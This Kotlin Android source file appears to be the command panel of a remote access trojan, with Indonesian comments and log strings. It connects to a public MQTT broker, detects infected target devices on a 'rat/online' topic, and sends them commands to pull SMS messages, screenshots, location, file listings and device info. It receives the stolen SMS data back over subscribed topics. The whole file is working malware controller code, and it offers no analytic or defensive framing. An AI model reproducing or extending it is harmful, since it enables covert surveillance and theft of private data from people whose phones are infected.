package com.example.controller

import android.os.Bundle
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.cardview.widget.CardView
import org.eclipse.paho.android.service.MqttAndroidClient
import org.eclipse.paho.client.mqttv3.*

class MainActivity : AppCompatActivity() {
    private lateinit var mqttClient: MqttAndroidClient
    private lateinit var tvLog: TextView
    private lateinit var tvTargetDevice: TextView
    private var targetDevice = ""
    // PAKAI WEBSOCKET
    private val broker = "ws://broker.hivemq.com:8000/mqtt" 

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        tvLog = findViewById(R.id.tv_log)
        tvTargetDevice = findViewById(R.id.tv_target_device)

        connect()

        fun sendCmd(c: String) {
            if (targetDevice.isNotEmpty()) {
                try {
                    if (mqttClient.isConnected) {
                        mqttClient.publish("rat/command/$targetDevice", MqttMessage(c.toByteArray()), null, null)
                        tvLog.append("\n> Mengirim perintah: $c")
                    } else {
                        tvLog.append("\n> Gagal: Controller Offline")
                        connect()
                    }
                } catch (e: Exception) { tvLog.append("\n> Error: ${e.message}") }
            } else { tvLog.append("\n> Target belum terdeteksi") }
        }

        findViewById<CardView>(R.id.card_sms).setOnClickListener { sendCmd("get_sms") }
        findViewById<CardView>(R.id.card_lock).setOnClickListener { sendCmd("get_device_info") }
        findViewById<CardView>(R.id.card_block).setOnClickListener { sendCmd("silent_mode") }
        findViewById<CardView>(R.id.card_screenshot).setOnClickListener { sendCmd("screenshot") }
        findViewById<CardView>(R.id.card_prank).setOnClickListener { sendCmd("prank_virus") }
        findViewById<CardView>(R.id.card_ilock).setOnClickListener { sendCmd("list_files") }
        findViewById<CardView>(R.id.card_location).setOnClickListener { sendCmd("get_location") }
        findViewById<CardView>(R.id.card_keylog).setOnClickListener { sendCmd("list_files") }
    }

    private fun connect() {
        try {
            mqttClient = MqttAndroidClient(this, broker, "controller_${System.currentTimeMillis()}")
            val options = MqttConnectOptions().apply { 
                isAutomaticReconnect = true
                isCleanSession = true
                connectionTimeout = 10 
            }
            
            mqttClient.setCallback(object : MqttCallback {
                override fun connectionLost(cause: Throwable?) {
                    runOnUiThread { tvLog.append("\n[-] Koneksi terputus, mencoba ulang...") }
                }
                override fun messageArrived(topic: String?, message: MqttMessage?) {
                    val msg = String(message?.payload ?: return)
                    runOnUiThread {
                        if (topic == "rat/online") {
                            if (targetDevice.isEmpty() || targetDevice != msg) {
                                targetDevice = msg
                                tvTargetDevice.text = "Target Device: $targetDevice"
                                tvLog.append("\n[+] Device terdeteksi: $targetDevice")
                                try {
                                    mqttClient.subscribe("rat/smshistory/$targetDevice", 1)
                                    mqttClient.subscribe("rat/sms/$targetDevice", 1)
                                    mqttClient.subscribe("rat/status/$targetDevice", 1)
                                } catch (e: Exception) {}
                            }
                        } else {
                            tvLog.append("\n[LOG] $msg")
                        }
                    }
                }
                override fun deliveryComplete(token: IMqttDeliveryToken?) {}
            })

            mqttClient.connect(options, null, object : IMqttActionListener {
                override fun onSuccess(asyncActionToken: IMqttToken?) {
                    runOnUiThread { tvLog.text = "Terkonek ke server. Mencari device..." }
                    try {
                        mqttClient.subscribe("rat/online", 1)
                    } catch (e: Exception) {}
                }
                override fun onFailure(asyncActionToken: IMqttToken?, exception: Throwable?) {
                    runOnUiThread { tvLog.text = "Gagal konek: ${exception?.message}. Coba lagi..." }
                    android.os.Handler(mainLooper).postDelayed({ connect() }, 5000)
                }
            })
        } catch (e: Exception) {
            runOnUiThread { tvLog.text = "Error: ${e.message}" }
        }
    }
}
